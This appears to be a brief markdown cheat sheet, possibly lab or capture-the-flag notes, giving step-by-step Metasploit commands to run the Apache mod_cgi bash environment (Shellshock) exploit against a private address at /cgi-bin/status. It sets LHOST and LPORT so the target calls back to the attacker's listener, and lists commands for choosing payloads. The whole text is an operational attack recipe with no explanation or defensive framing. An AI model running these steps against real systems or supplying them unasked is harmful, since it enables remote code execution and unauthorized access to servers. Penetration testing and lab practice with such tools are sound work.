## Metasploit Usage

* Start metasploit: `sudo msfconsole`
* Use cupcake exploit: `use exploit/multi/http/apache_mod_cgi_bash_env_exec`
* Show options: `options`
* Set host: `set RHOST 10.0.5.23`
* Set target uri: `set TARGETURI /cgi-bin/status`
* Set lhost: `set LHOST wg0`
* Set lport: `set LPORT 443`
* Execute the exploit: `exploit`

#### Payloads:
* Show payloads: `show payloads`
* Set payload: `set payload PAYLOAD`

